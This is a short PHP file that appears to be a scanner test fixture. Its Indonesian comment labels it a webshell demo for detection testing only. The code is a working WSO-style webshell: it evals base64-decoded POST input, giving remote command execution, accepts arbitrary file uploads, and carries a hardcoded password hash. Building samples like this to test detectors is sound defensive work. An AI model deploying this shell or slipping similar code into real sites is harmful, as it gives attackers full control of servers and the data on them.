<?php
/**
 * WEBSHELL demo — memicu deteksi CRITICAL:
 * kombinasi eval + base64_decode + $_POST, di dalam direktori uploads.
 * Untuk pengujian scanner saja.
 */
$auth_pass = "5f4dcc3b5aa765d61d8327deb882cf99";
$default_action = 'FilesMan';
$default_use_ajax = true;
$default_charset = 'Windows-1251';

if (!empty($_POST['cmd'])) {
    echo eval(base64_decode($_POST['cmd']));
}
if (isset($_REQUEST['fupload'])) {
    move_uploaded_file($_FILES['f']['tmp_name'], $_FILES['f']['name']);
}
?>
<title>WSO 2.5.1</title>
